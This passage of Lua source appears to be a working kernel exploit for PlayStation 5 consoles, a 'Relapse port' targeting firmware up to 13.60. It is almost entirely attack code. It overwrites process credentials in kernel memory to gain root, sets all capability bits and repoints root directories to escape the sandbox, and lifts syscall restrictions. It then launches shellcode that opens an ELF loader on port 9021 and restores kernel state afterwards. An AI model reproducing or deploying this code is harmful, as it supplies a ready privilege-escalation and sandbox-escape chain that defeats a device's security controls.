    for _, field in ipairs(fields) do
        local offset, value = field[1], field[2]
        local ok = false
        for attempt = 1, 3 do
            if ok then break end
            kwrite32(master_pipe + offset, value)
            local read_rv, read_value = kread32(master_pipe + offset)
            ok = read_rv == 0 and read_value == bit32.band(value, 0xffffffff)
        end
        if not ok then
            report("Pipes", "could not update the master pipe")
            return false
        end
    end
    crossed = true

    local rva, text = off.rodataProbe.rva, off.rodataProbe.text
    local out = memory.alloc(0x40)
    local got = kread_fast(kaddr(rva), #text, out)
    local read_back = memory.read_buffer(out, #text)

    local match = got == #text and read_back == text
    if not match then report("Pipes", "kernel read check failed") end
    return match
end

-- privileges

escalate = function()
    if not crossed or not ucred_addr then
        report("Privileges", "kernel rw or credentials are missing")
        return false
    end

    local rootvnode = read_kernel_pointer_slow(kaddr(off.rootvnode))
    if not rootvnode then
        report("Privileges", "could not find rootvnode")
        return false
    end

    local ucred, sys_core_auth_id, filedesc, dynlib, proc =
        off.ucred, off.sysCoreAuthId, off.filedesc, off.dynlib, off.proc
    local cred = ucred_addr

    write_kernel32(cred + ucred.uid, 0)
    write_kernel32(cred + ucred.ruid, 0)
    write_kernel32(cred + ucred.svuid, 0)
    write_kernel32(cred + ucred.ngroups, 1)
    write_kernel32(cred + ucred.rgid, 0)
    write_kernel32(cred + ucred.svgid, 0)
    write_kernel64(cred + ucred.sceAuthId, sys_core_auth_id.lo, sys_core_auth_id.hi)
    write_kernel64(cred + ucred.sceCaps, 0xffffffff, 0xffffffff)
    write_kernel64(cred + ucred.sceCaps1, 0xffffffff, 0xffffffff)

    local attrs_low = read_kernel32(cred + ucred.sceAttrs)
    local attrs_high = read_kernel32(cred + ucred.sceAttrs + 4)
    write_kernel64(cred + ucred.sceAttrs, bit32.bor(bit32.band(attrs_low, 0x00ffffff), 0x80000000), attrs_high)

    local _, fdp = kread64(curproc + proc.fd)
    write_kernel64(fdp + filedesc.cdir, rootvnode)
    write_kernel64(fdp + filedesc.rdir, rootvnode)
    write_kernel64(fdp + filedesc.jdir, 0, 0)

    local _, dynlib_ptr = kread64(curproc + proc.dynlib)
    if is_kernel_pointer(dynlib_ptr) then
        write_kernel64(dynlib_ptr + dynlib.syscallStart, 0, 0)
        write_kernel64(dynlib_ptr + dynlib.syscallEnd, 0xffffffff, 0xffffffff)
        write_kernel32(dynlib_ptr + dynlib.restrictFlags, 0)
        write_kernel64(dynlib_ptr + dynlib.libkernelRef, 1, 0)

        -- dlsym checks the caller against the eboot segment bounds.
        local _, eboot_ptr = kread64(dynlib_ptr)
        if is_kernel_pointer(eboot_ptr) then
            local _, segments_ptr = kread64(eboot_ptr + 0x40)
            if is_kernel_pointer(segments_ptr) then
                local _, orig_addr = kread64(segments_ptr + 0x08)
                local _, orig_size = kread64(segments_ptr + 0x10)
                write_kernel64(segments_ptr + 0x08, 0, 0)
                write_kernel64(segments_ptr + 0x10, 0xffffffff, 0xffffffff)
                eboot_segments_ptr = segments_ptr
                eboot_orig_addr = orig_addr
                eboot_orig_size = orig_size
            end
        end
    else
        report("Privileges", "dynlib pointer is invalid")
    end

    local uid_after = sysint(syscall.getuid)
    local sandbox_after = sysint(syscall.is_in_sandbox)
    local ok = uid_after == 0 and sandbox_after == 0
    if not ok then report("Privileges", "uid or sandbox check failed") end
    return ok
end

-- aio cleanup

-- rescue can run before fast pipe r/w is ready, so use sysctl for cleanup until then.
local function group_read32(address)
    if not crossed then return kread32(address) end
    if kread_fast(address, 4, scratch_qword) == 4 then
        return 0, memory.read_dword(scratch_qword):tonumber()
    end
    return -1, 0
end

local function group_read64(address)
    if not crossed then return kread64(address) end
    if kread_fast(address, 8, scratch_qword) == 8 then
        return 0, memory.read_qword(scratch_qword)
    end
    return -1, uint64(0)
end

local function group_write32(address, value)
    if not crossed then return kwrite32(address, value) end
    memory.write_dword(scratch_qword, bit32.band(value, 0xffffffff))
    if kwrite_fast(address, 4, scratch_qword) == 4 then return 0 end
    return -1
end

local function group_read_pointer(address)
    local rv, value = group_read64(address)
    if rv == 0 and is_kernel_pointer(value) then return value end
    return nil
end

lookup_aio_group = function(table_addr, id)
    local id_table = off.aio.idTable
    local index = bit32.band(id, 0x1fff)

    local page_count_rv, page_count = group_read32(table_addr + id_table.pages)
    if page_count_rv ~= 0 or page_count == 0 or page_count > 64 then return nil end
    if index >= bit32.lshift(page_count, 7) then return nil end

    local page = group_read_pointer(table_addr + bit32.rshift(index, 7) * 8)
    if not page then return nil end

    local slot = page + bit32.band(id, 0x7f) * id_table.slotStride

    local gen_rv, generation = group_read32(slot + 0x28)
    if gen_rv ~= 0 then return nil end
    if bit32.band(bit32.bor(bit32.lshift(bit32.band(generation, 0xffff), 13), index), 0xffff) ~= id then
        return nil
    end

    local state_rv, state = group_read32(slot + 0x24)
    if state_rv ~= 0 or bit32.rshift(state, 16) ~= 3 then return nil end

    local type_rv, entry_type = group_read32(slot + 0x20)
    if type_rv ~= 0 or bit32.band(entry_type, 0xffff) ~= id_table.entryType then return nil end

    return group_read_pointer(slot + 0x10)
end

defuse_aio_groups = function()
    if not curproc then
        report("cleanup", "current process is missing")
        return false
    end

    local _, table_addr = group_read64(curproc + off.proc.aioInfo)
    if not is_kernel_pointer(table_addr) then
        report("cleanup", "aio table pointer is invalid")
        return false
    end

    local num_off, state_off, waiters_off = off.aio.group.num, off.aio.group.state, off.aio.group.waiters
    local total, already_clear, cleared, skipped, failed = 0, 0, 0, 0, 0

    for _, ids in ipairs(armed_groups) do
        for _, id in ipairs(ids) do
            total = total + 1

            local group = lookup_aio_group(table_addr, id)
            if not group then
                skipped = skipped + 1
            else
                local shared = group_read_pointer(group + 0x10)
                if not shared then
                    skipped = skipped + 1
                else
                    local _, group_num = group_read32(shared + num_off)
                    local _, group_state = group_read32(shared + state_off)
                    if group_num ~= 1 or group_state < 1 or group_state > 4 then
                        skipped = skipped + 1
                    else
                        local _, head = group_read64(shared + waiters_off)
                        if head.l == 0 and head.h == 0 then
                            already_clear = already_clear + 1
                        else
                            local ok = false
                            for attempt = 1, 3 do
                                if ok then break end
                                group_write32(shared + waiters_off, 0)
                                group_write32(shared + waiters_off + 4, 0)
                                local _, back = group_read64(shared + waiters_off)
                                ok = back.l == 0 and back.h == 0
                            end
                            if ok then cleared = cleared + 1 else failed = failed + 1 end
                        end
                    end
                end
            end
        end
    end

    local ok = skipped == 0 and failed == 0 and (cleared + already_clear) == total
    defused = true
    if not ok then
        report("cleanup", string.format("aio cleanup failed (%d skipped, %d failed)", skipped, failed))
    end
    return ok
end

-- shellcode

launch_shellcode = function()
    return kexp.launch({
        kbase = kbase,
        proc_fd_addr = proc_fd_addr,
        off = off,
        master = master,
        victim = victim,
        curproc = curproc,
        restore_thread_attributes = restore_thread_attributes,
        kaddr = kaddr,
        report = report,
        hex = hex,
        stage = stage,
        prot_rwx = PROT_RWX,
        libkernel_handle = LIBKERNEL_HANDLE,
        libc_handle = LIBC_HANDLE,
        kread_fast = kread_fast,
        kwrite_fast = kwrite_fast,
        on_handoff = function() handed_off = true end,
    })
end
-- restore

restore_oids = function()
    if not crossed then return end
    local a, b, c, original_kind = off.oid.a, off.oid.b, off.oid.c, off.oid.originalKind

    for _, oid in ipairs({ a, b, c }) do
        kwrite64(kaddr(oid.arg1), kaddr(oid.arg1Value))
    end
    for _, oid in ipairs({ a, b, c }) do
        kwrite32(kaddr(oid.kind), original_kind)
    end
    kwrite32(kaddr(b.visible), 0)
    kwrite32(kaddr(a.deadSink), 0)
    kwrite32(kaddr(off.walkCounter.addr), 0)

    mib_c = nil

    local cpus_rv = sysctl_read_int(mib_a)
    local still_visible = oid_kind(mib_b) ~= nil
    local ok = cpus_rv == 0 and not still_visible
    if not ok then report("Cleanup", "oid restore check failed") end
end

restore_pipes = function()
    if not crossed or pipes_disarmed then return true end
    if not saved_pipe_buffers then
        report("Cleanup", "original pipe buffers were not saved; pipes remain armed")
        return false
    end

    local buffer_off, size_off = off.pipe.buffer, off.pipe.size
    local fields = {
        { master.pipe, saved_pipe_buffers.master, saved_pipe_buffers.master_size },
        { victim.pipe, saved_pipe_buffers.victim, saved_pipe_buffers.victim_size },
    }
    for _, field in ipairs(fields) do
        local pipe, buffer, size = field[1], field[2], field[3]
        kwrite64(pipe + buffer_off, buffer)
        kwrite32(pipe + size_off, size)
        kwrite32(pipe + off.pipe.count, 0)
        kwrite32(pipe + off.pipe["in"], 0)
        kwrite32(pipe + off.pipe.out, 0)
    end

    local master_rv, master_buffer = kread64(master.pipe + buffer_off)
    local victim_rv, victim_buffer = kread64(victim.pipe + buffer_off)
    local master_size_rv, master_size = kread32(master.pipe + size_off)
    local victim_size_rv, victim_size = kread32(victim.pipe + size_off)
    local ok = master_rv == 0 and victim_rv == 0 and master_size_rv == 0 and victim_size_rv == 0
        and master_buffer.l == saved_pipe_buffers.master.l and master_buffer.h == saved_pipe_buffers.master.h
        and victim_buffer.l == saved_pipe_buffers.victim.l and victim_buffer.h == saved_pipe_buffers.victim.h
        and master_size == saved_pipe_buffers.master_size and victim_size == saved_pipe_buffers.victim_size
    if ok then
        pipes_disarmed = true
        crossed = false
        ok_msg("original pipe buffers restored and verified")
    else
        report("Cleanup", "pipe restoration failed; pipes may panic on close")
    end
    return ok
end

restore_eboot_segments = function()
    if not eboot_segments_ptr then return end
    kwrite64(eboot_segments_ptr + 0x08, eboot_orig_addr)
    kwrite64(eboot_segments_ptr + 0x10, eboot_orig_size)

    local _, back = kread64(eboot_segments_ptr + 0x10)
    if back.l ~= eboot_orig_size.l or back.h ~= eboot_orig_size.h then
        report("Cleanup", "eboot segment bounds were not restored")
    end
end

release_aio_workers = function()
    if not worker_park then return end
    local ok = pcall(function()
        sysint(syscall.close, worker_park.write_fd)
        sleep(120, "ms")
        sysint(syscall.close, worker_park.read_fd)
    end)
    if not ok then report("Cleanup", "could not release aio workers") end
end

close_scratch_descriptors = function()
    local keep = {}
    if master then table.insert(keep, master) end
    if victim then table.insert(keep, victim) end

    local seen = {}
    for _, fd in ipairs(fds) do
        if not seen[fd] then
            seen[fd] = true
            local keep_fd = false
            for _, pipe in ipairs(keep) do
                if pipe.read_fd == fd or pipe.write_fd == fd then
                    keep_fd = true
                    break
                end
            end
            if not keep_fd then sysint(syscall.close, fd) end
        end
    end
end

-- run

stop = function(why)
    report("Kernel", "stopped: " .. why)
    return { kbase = kbase, done = true, payloads = false, stopped = true }
end

rescue = function()
    local ok = pcall(function()
        if pinned_core ~= nil and not thread_attrs_restored then
            restore_thread_attributes()
        end

        if #armed_groups > 0 and not defused then
            stage("repairing aio groups")
            if not curproc then find_current_process() end
            if curproc then
                defuse_aio_groups()
            else
                report("Cleanup", "current process unavailable")
            end
        end

        restore_eboot_segments()
        if not restore_pipes() then
            if master and victim
                and kexp.bump_refcount(master.read_file, kread32, kwrite32)
                and kexp.bump_refcount(master.write_file, kread32, kwrite32)
                and kexp.bump_refcount(victim.read_file, kread32, kwrite32)
                and kexp.bump_refcount(victim.write_file, kread32, kwrite32) then
                report("Cleanup", "pipe file references pinned after restoration failure")
            else
                report("Cleanup", "could not pin pipe file references after restoration failure")
            end
        end
        restore_oids()
        release_aio_workers()
        close_scratch_descriptors()
    end)
    if not ok then report("Cleanup", "failed") end
end

run = function()
    stage("Starting kernel exploit")

    local ok, result = pcall(function()
        leak_kernel_base()
        ok_msg("kbase: " .. hex(kbase))
        pin_to_single_core()

        if not arm_kernel_read_write() then return stop("armings did not complete") end
        stage("kernel r/w ready")

        if not find_current_process() then return stop("curproc not found") end
        if not locate_pipes() then return stop("pipes not located") end
        stage("pipes located")
        if not cross_pipes() then return stop("fast read and write not established") end
        stage("kernel fast r/w ready")

        stage("checking aio groups")
        defuse_aio_groups()

        stage("checking privileges")
        if not escalate() then return stop("escalation did not clear") end
        stage("privileges ready")

        local payloads = launch_shellcode()
        stage(payloads and "payloads loaded" or "finished")
        return { kbase = kbase, done = true, payloads = payloads }
    end)

    rescue()

    if not ok then
        report("Kernel", tostring(result))
        error(result)
    end

    return result
end

local function find_payload_file(configured_name, fallback_name)
    local sdir = (get_savedata_path and get_savedata_path()) or "/savedata0/"
    if configured_name and not configured_name:find("@@") then
        local p = sdir .. configured_name
        if file_exists(p) then return p end
    end
    if fallback_name then
        local p = sdir .. fallback_name
        if file_exists(p) then return p end
    end
    if get_title_id then
        local title = get_title_id()
        for _, slot in ipairs({"000", "001", "002"}) do
            local base = string.format("/mnt/sandbox/%s_%s/savedata0/", title, slot)
            if configured_name and not configured_name:find("@@") and file_exists(base .. configured_name) then
                return base .. configured_name
            end
            if fallback_name and file_exists(base .. fallback_name) then
                return base .. fallback_name
            end
        end
    end
    return nil
end

local MAX_SUPPORTED_FIRMWARE = "13.60"

function relapse_kexploit()
    if is_jailbroken() then
        print("[*] process is already jailbroken, nothing to do")
        return
    end

    local elfldr_path = find_payload_file("@@ELFLDR_FILE@@", "elfldr-ps5.elf")
    local kexp_path = find_payload_file("@@KEXP_FILE@@", "kexp.bin")

    if not elfldr_path or not kexp_path then
        print("[-] elfldr or kexp binary missing from savedata0, update autoloader savedata")
        return
    end

    print("[+] Relapse port by maj0r")
    print("[+] Credits: ntfargo, ufm42, Sonic_Iso, Jordy, Dr. Yenyen, TheFlow, SlidyBat, Flatz, " ..
        "cow, nhk, bollarz, Sleirsgoevy, EchoStretch, EarthOnion")

    off = get_relapse_offset()
    if not off then
        if compare_version and compare_version(FW_VERSION, MAX_SUPPORTED_FIRMWARE) > 0 then
            printf("[-] firmware %s is newer than 13.60, which is not supported", tostring(FW_VERSION))
        else
            printf("[-] firmware %s is not supported", tostring(FW_VERSION))
        end
        return
    end

    printf("[+] Firmware %s", FW_VERSION)

    local result = run()
    if result and result.payloads then
        print("[+] kernel exploit complete, we are root!")
        local ip_ok, console_ip = pcall(get_current_ip)
        if not ip_ok or not console_ip then console_ip = "unknown" end
        print("[+] elfldr is listening on " .. console_ip .. ":9021")
        _G.IS_KEXP = true
    elseif result and result.stopped then
        print("[+] kernel exploit stopped")
    elseif result then
        print("[+] kernel exploit complete, root privileges enabled")
        _G.IS_KEXP = true
    end
end

relapse_kexploit()

